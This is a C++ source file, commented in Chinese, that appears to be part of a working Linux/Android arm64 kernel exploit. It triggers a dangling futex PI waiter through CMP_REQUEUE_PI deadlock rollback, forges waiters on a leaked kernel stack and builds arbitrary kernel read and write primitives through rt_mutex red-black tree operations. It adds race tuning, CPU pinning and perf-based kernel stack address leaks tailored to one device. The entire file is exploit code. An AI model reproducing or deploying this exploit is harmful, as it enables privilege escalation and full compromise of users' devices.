#include "prim.h"
#include <cstring>
#include <fcntl.h>
#include <unistd.h>
#include <ctime>
#include <thread>
#include <csignal>
#include <sys/resource.h>
#include <linux/perf_event.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <asm-generic/unistd.h>
#include <linux/futex.h>
#include <cstdio>
#include <sched.h>
#include <cstdlib>
#include "../const.h"
#include "../tools.h"
using std::cout, std::dec, std::hex, std::endl;
// 诊断：把节点写入设备文件并 fsync，设备掉线时仍能判断执行到了哪一步
static void gate_log(const char *s) {
    int fd = open("/data/local/tmp/gl_gate.log", O_WRONLY | O_CREAT | O_APPEND, 0666);
    if (fd >= 0) {
        ssize_t n = write(fd, s, strlen(s));
        (void)n;
        fsync(fd);
        close(fd);
    }
    pstr(s);
}

// ---- chain 期间 perf IP 采样追踪（诊断）：logger 线程把 sample IP 增量写文件并 fsync ----
static int g_tr_fd = -1;
static void *g_tr_buf = nullptr;
static size_t g_tr_sz = 0;
static volatile bool g_tr_run = false;

static void chain_trace_logger() {
    auto *h = (perf_event_mmap_page*)g_tr_buf;
    uint64_t seen = 0;
    int fd = open("/data/local/tmp/gl_chain.log", O_WRONLY | O_CREAT | O_APPEND, 0666);
    char *d = (char*)g_tr_buf + h->data_offset;
    while (g_tr_run) {
        uint64_t dh = h->data_head;
        __sync_synchronize();
        if (dh > seen) {
            char lb[4096]; int n = 0;
            for (uint64_t pos = seen; pos + 8 <= dh; ) {
                auto *eh = (perf_event_header*)(d + pos);
                if (eh->size == 0) break;
                if (eh->type == PERF_RECORD_SAMPLE && eh->size >= 24) {
                    if (n > 3000) { if (fd >= 0) { write(fd, lb, n); fsync(fd); } n = 0; }
                    char *pp = (char*)eh + 8;
                    char *ee = (char*)eh + eh->size;
                    uint64_t ip = *(uint64_t*)pp; pp += 8;
                    uint64_t nr = *(uint64_t*)pp; pp += 8;
                    if (nr > 32) nr = 32;
                    n += snprintf(lb + n, sizeof(lb) - n, "S %llx %llu", (unsigned long long)ip, (unsigned long long)nr);
                    for (uint64_t k = 0; k < nr && pp + 8 <= ee; k++, pp += 8) {
                        uint64_t v = *(uint64_t*)pp;
                        n += snprintf(lb + n, sizeof(lb) - n, " %llx", (unsigned long long)v);
                    }
                    n += snprintf(lb + n, sizeof(lb) - n, "\n");
                    if (n > 3000) { if (fd >= 0) { write(fd, lb, n); fsync(fd); } n = 0; }
                }
                pos += eh->size;
            }
            if (n > 0 && fd >= 0) { write(fd, lb, n); fsync(fd); }
            seen = dh;
        }
        usleep(10000);
    }
    if (fd >= 0) close(fd);
}

static void start_chain_trace() {
    if (g_tr_fd >= 0) return;
    perf_event_attr a{};
    a.size = sizeof(a);
    a.type = PERF_TYPE_HARDWARE;
    a.config = PERF_COUNT_HW_CPU_CYCLES;
    a.sample_period = 5000;
    a.exclude_user = 1;
    a.exclude_callchain_user = 1;
    a.disabled = 1;
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_CALLCHAIN;
    a.sample_max_stack = 24;
    int fd = (int)syscall(SYS_perf_event_open, &a, 0, -1, -1, 0);
    if (fd < 0) { pstr("[trace] chain trace perf_event_open fail\n"); return; }
    g_tr_sz = (size_t)sysconf(_SC_PAGESIZE) * 33;
    void *b = mmap(nullptr, g_tr_sz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (b == MAP_FAILED) { close(fd); return; }
    g_tr_fd = fd; g_tr_buf = b;
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    g_tr_run = true;
    std::thread(chain_trace_logger).detach();
}


// XYAO-W00 实测（锁屏低负载）分核：consumer 固定 CPU 4、waiter 固定 CPU 8，整链 9/10（未分核 4/13）。
// 4/8 是非 SMT 兄弟的两个物理核；不要改成同核或同一物理核的兄弟核。仅适用于本工程支持的 XYAO-W00。
static constexpr int kConsumerCpu = 4;
static constexpr int kWaiterCpu = 8;

static void pin_current_to_cpu(const char *role, int cpu) {
    cpu_set_t set; CPU_ZERO(&set); CPU_SET(cpu, &set);
    if (sched_setaffinity(0, sizeof(set), &set) != 0) {
        char b[160]; snprintf(b, sizeof(b), "[pin] %s -> cpu %d failed: %s\n", role, cpu, strerror(errno)); pstr(b);
        return;
    }
    char b[96]; snprintf(b, sizeof(b), "[pin] %s -> cpu %d\n", role, cpu); pstr(b);
}

// 用 perf PERF_SAMPLE_REGS_INTR 采本线程内核态 SP，按 THREAD_SIZE(0x4000) 对齐推内核栈顶
static unsigned long probe_kstack_top() {
    perf_event_attr a{};
    a.size = sizeof(a);
    a.type = PERF_TYPE_HARDWARE;
    a.config = PERF_COUNT_HW_CPU_CYCLES;
    a.sample_period = 50000;
    a.exclude_user = 1;
    a.exclude_callchain_user = 1;
    a.disabled = 1;
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    a.sample_regs_intr = (1ULL << 31) | (1ULL << 32); // arm64: SP=31, PC=32
    int fd = (int)syscall(SYS_perf_event_open, &a, 0, -1, -1, 0);
    if (fd < 0) { pstr("[trace] kstack probe perf_event_open fail\n"); return 0; }
    size_t sz = (size_t)sysconf(_SC_PAGESIZE) * 33;
    void *b = mmap(nullptr, sz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (b == MAP_FAILED) { close(fd); return 0; }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    for (long i = 0; i < 200000L; i++) syscall(SYS_gettid);
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    auto *h = (perf_event_mmap_page*)b;
    uint64_t dh = h->data_head;
    __sync_synchronize();
    char *d = (char*)b + h->data_offset;
    unsigned long tops[8]; int cnt[8]; int nt = 0;
    for (uint64_t pos = 0; pos + 8 <= dh; ) {
        auto *eh = (perf_event_header*)(d + pos);
        if (eh->size == 0) break;
        if (eh->type == PERF_RECORD_SAMPLE) {
            char *q = (char*)eh + sizeof(perf_event_header);
            char *end = (char*)eh + eh->size;
            if (q + 16 <= end) {
                q += 8; // ip
                uint64_t abi = *(uint64_t*)q; q += 8;
                if (abi != 0 && q + 16 <= end) {
                    uint64_t sp = *(uint64_t*)q;
                    if ((sp >> 48) == 0xffff) {
                        unsigned long top = (sp + 0x3fff) & ~0x3fffUL;
                        int i = 0; for (; i < nt; i++) if (tops[i] == top) break;
                        if (i == nt && nt < 8) { tops[nt] = top; cnt[nt] = 0; nt++; }
                        if (i < nt) cnt[i]++;
                    }
                }
            }
        }
        pos += eh->size;
    }
    munmap(b, sz); close(fd);
    int best = -1;
    for (int i = 0; i < nt; i++) if (best < 0 || cnt[i] > cnt[best]) best = i;
    if (best < 0) return 0;
    {
        int total = 0; for (int i = 0; i < nt; i++) total += cnt[i];
        char pb[256];
        snprintf(pb, sizeof(pb), "[probe] best=%lx votes=%d total=%d nt=%d\n", tops[best], cnt[best], total, nt);
        pstr(pb);
        for (int i = 0; i < nt; i++) {
            char qb[128];
            snprintf(qb, sizeof(qb), "[probe] cluster %lx: %d\n", tops[i], cnt[i]);
            pstr(qb);
        }
    }
    return tops[best];
}

void Prim::read_rt(unsigned long addr, std::vector<unsigned long> &data, unsigned long n, int layout) {
    std::lock_guard ul(rw_mtx);
    Print print("红黑树读");
    if (layout == 2) {
        print("2号布局是0写，无法用于读原语，请选择0或1号");
        exit(1);
    }
    //上次读的位置不用再写
    if (addr == addr_last_read && layout == layout_last_read) {
        data = get_api(n);
        return;
    }
    //新位置消耗一个槽
    write_rt_no_lock(LINK_TCPMEM_DATA+slide, addr, layout);
    data = get_api(n);
    addr_last_read = addr;
    layout_last_read = layout;
}

void Prim::write_rt(unsigned long addr, unsigned long val, int layout) {
    std::lock_guard lg(rw_mtx);
    write_rt_no_lock(addr, val, layout);
}

void Prim::cleanup_now() {
    dontuse = true;
    Print print("Prim显式放锁");
    {
        std::lock_guard lg(cv_mtx);
        cleanup = true;
    }
    cv.notify_all();
    if (w.joinable()) w.join();
    if (o.joinable()) o.join();
    cout << dec;
    print("同次开机下次运行请设置SLOT=",SLOT);
}

void Prim::write_rt_no_lock(unsigned long addr, unsigned long val, int layout) {
    Print print("红黑树写");
    VICTIM = addr;
    PAYLOAD = val;
    if (layout == 2) PAYLOAD = 0;
    LOCK = LINK_LOCK_START + SLOT*LINK_SLOT_SIZE + slide;
    // 已泄漏 W 的内核栈顶：fake rt_mutex 放在 vregs(栈顶-0x4a0)+0x10，并预填 fake_w0（见 sig_handler）
    if (auto top = g_kstack_top.load()) LOCK = top - 0x4a0 + 0x10;
    // 诊断用：允许指定一个已初始化的静态 spinlock 区域充当 fake rt_mutex（默认仍是零 BSS 槽）
    if (auto la = getenv("LOCK_ADDR")) LOCK = std::stoul(la, nullptr, 16);
    update_waiter_layout();//修改了字段，需要先更新布局
    cout << hex;
    print("===== SLOT=",std::to_string(SLOT)," VICTIM=",VICTIM," PAYLOAD=",PAYLOAD," LAYOUT=",layout);
    cout << dec;
    check_addr(layout);
    WAITER = waiter_layout[layout];//再更新WAITER
    //通知涂栈
    {
        std::lock_guard lg1(cv_mtx);
        place_stack = true;
    }
    cv.notify_one();
    while (!w_done) {
        asm volatile("yield");
    }
    //此后到消费完别做其他事
    consumer(); //消费
    ++SLOT;
    print("##### 结束");
    if (getenv("GATE_TEST") || getenv("STOP_AFTER_CONSUME")) {
        // 诊断停点：首次消费返回后不再继续下一次消费，保持现场等待主机观察
        if (getenv("NO_GATE_LOG")) pstr("[trace] parking (NO_GATE_LOG pstr)\n");
        else gate_log("[trace] first sched_setattr returned, parking (STOP_AFTER_CONSUME)\n");
        for (;;) pause();
    }
}

Prim::Prim() {
    // 先设置调用线程（consumer/main）的 affinity，再建 W/O，使它们继承同一 mask；W 再按需覆盖。
    pin_current_to_cpu("consumer", kConsumerCpu);
    Print print("Prim构造");
    //如果不是lock_free，会退化成锁，触发系统调用，影响利用链。可换成std::atomic_flag
    static_assert(std::atomic<bool>::is_always_lock_free);
    w = std::thread(&Prim::waiter, this);
    o = std::thread(&Prim::owner, this);
    while (!w_owns_chain || !o_owns_target) //等两线程拿到自己的锁
        asm volatile("yield");
    mysleep(100);//等形成死锁（未触发）
    //触发waiter悬垂指针
    errno = 0;
    long r = cmp_requeue_pi(&f_wait, &f_target, 0); //触发死锁并回滚
    if (r < 0 && errno == EDEADLK) {
        print("-EDEADLK 触发成功");
    }
    else {
        print("没拿到 -EDEADLK：CMP_REQUEUE_PI 返回", r, " 错误信息：", strerror(errno));
        exit(1);
    }
    // E4b: -EDEADLK 成功后再把 W 的 nice 预置 19：第一次 sched_setattr 的 oldprio 已经是 139，
    // 不会再 prio_changed_fair→resched_curr→IPI 踩掉 waiter。早设（waiter 线程一开始）会破坏 -EDEADLK 触发。
    if (!getenv("NO_PRESET_NICE") && !getenv("E4C_NICE0")) setpriority(PRIO_PROCESS, (id_t)w_tid, 19);
    //读这个环境变量一定要在读w_door前，不然窗口会变长，DELTA无效
    if (auto p = getenv("DELTA")) {
        delay_us = std::stoi(p);//单位是微秒
        print("用户给定DELTA=",delay_us);
    }
    else if (!getenv("REAL")) {
        print("没给DELTA，默认5000微秒");
        delay_us = 5000;
    }
    else {
        print("没给DELTA，默认20微秒");
        delay_us = 20;
    }
    //构造可变长有界读条件：把maxlen写成负数
    write_rt(LINK_TCPMEM_DATA + 4 + slide, LINK_LOCK_START + (LINK_SLOT_MAX+1)*LINK_SLOT_SIZE + slide, 0);
    print("可变长有界读原语构建完成");
}

Prim::~Prim() {
    Print print("Prim析构");
    {
        std::lock_guard lg(cv_mtx);
        cleanup = true;
    }
    cv.notify_all();
    if (w.joinable()) w.join();
    if (o.joinable()) o.join();
    cout << dec;
    print("同次开机下次运行请设置SLOT=",SLOT);
}

void Prim::waiter() {
    Print print("W");
    w_tid = my_tid();
    pin_current_to_cpu("waiter", kWaiterCpu);
    {
        unsigned long top = probe_kstack_top();
        g_kstack_top.store(top);
        print("W kstack_top=", ultohex(top, true));
    }
    lock_pi(&f_chain);
    w_owns_chain = true;
    wait_requeue_pi(&f_wait, &f_target);
    while (true) {
        std::unique_lock ul(cv_mtx);
        cv.wait(ul, [&]{return cleanup || place_stack;});
        if (cleanup) break;
        place_stack = false;
        ul.unlock();
        pstr("[trace] W got place_stack -> setup_altstack\n");
        setup_altstack();
        pstr("[trace] W setup_altstack done -> tgkill fill\n");
        syscall(__NR_tgkill, getpid(), my_tid(), SIGUSR1); //涂完后自动设w_done
        // 信号返回时 rt_sigreturn 已把伪 waiter 写到内核栈；这里保持用户态自旋、不再发 syscall，
        // 否则回到 cv.wait 的新 syscall 帧会覆盖掉它还来不及被消费的内容。
        w_ready = true;
        while (w_done) asm volatile("yield");
        w_ready = false;
    }
    //收尾，防止内核读到悬垂waiter崩溃
    unlock_pi(&f_chain);
    print("放锁收尾成功");
}

void Prim::owner() {
    Print print("O");
    lock_pi(&f_target);
    o_owns_target = true;
    if (getenv("GATE_TEST")) {
        // 单变量诊断（对齐 ALN 的 owner 优先级门）：owner nice=10 → prio 130，
        // 使 sched_setattr 后 W 的 p->prio=min(139,130)=130 与伪造 waiter->prio 相等。
        if (setpriority(PRIO_PROCESS, (id_t)my_tid(), 10) != 0) {
            print("GATE_TEST setpriority失败：", strerror(errno));
            exit(1);
        }
        errno = 0;
        int nice_v = getpriority(PRIO_PROCESS, (id_t)my_tid());
        print("GATE_TEST owner nice=", nice_v);
    } else {
        sched_setattr_policy(my_tid(), SCHED_BATCH);
    }
    while (!w_owns_chain)
        asm volatile("yield");
    lock_pi(&f_chain);
    {
        std::unique_lock ul(cv_mtx);
        cv.wait(ul, [&]{return cleanup;});
        ul.unlock();
    }
    //收尾，防止内核读到悬垂waiter崩溃
    unlock_pi(&f_chain);
    unlock_pi(&f_target);
    print("放锁收尾成功");
}

void Prim::consumer() {
    // 消费窗口内不做任何会进入内核的日志/文件 I/O：write 会把 waiter 悬垂窗口拉长。
    // 这是实测默认配置的一部分（配合 CPU 4/8 分核，锁屏低负载整链 9/10）；窗口外日志照常。
    //此后到消费完别做其他事
    if (delay_us > 0) {
        auto until = rdcnt() + delay_us * (frq / 1000'000UL);
        while (rdcnt() < until) {
            asm volatile("yield");
        }
    }
    while (!w_ready) asm volatile("yield");
    if (getenv("CHAIN_TRACE")) start_chain_trace();
    int prefd = -1;
    if (getenv("PREOPEN_LOG")) {
        prefd = open("/data/local/tmp/gl_after.log", O_WRONLY | O_CREAT | O_APPEND, 0666);
        if (prefd >= 0) {
            const char *bm = "[PREOPEN] before sched_setattr\n";
            write(prefd, bm, strlen(bm));
            fsync(prefd);
            int dfd = open("/data/local/tmp", O_RDONLY | O_DIRECTORY);
            if (dfd >= 0) { fsync(dfd); close(dfd); }
        }
    }
    long sr = sched_setattr_batch(w_tid);//消费
    if (prefd >= 0) {
        const char *pm = "[PREOPEN] after sched_setattr returned\n";
        write(prefd, pm, strlen(pm));
        fsync(prefd);
    }
    if (getenv("NO_GATE_LOG")) pstr("[trace] after sched_setattr returned (pstr)\n");
    else gate_log("[trace] after sched_setattr returned\n");
    w_done = false; // 每次消费重新涂栈（W 据此退出用户态自旋）
    w_ready = false;
    Print print("consumer");
    if (sr < 0) {
        print("消费失败",strerror(errno));
        exit(1);
    }
}
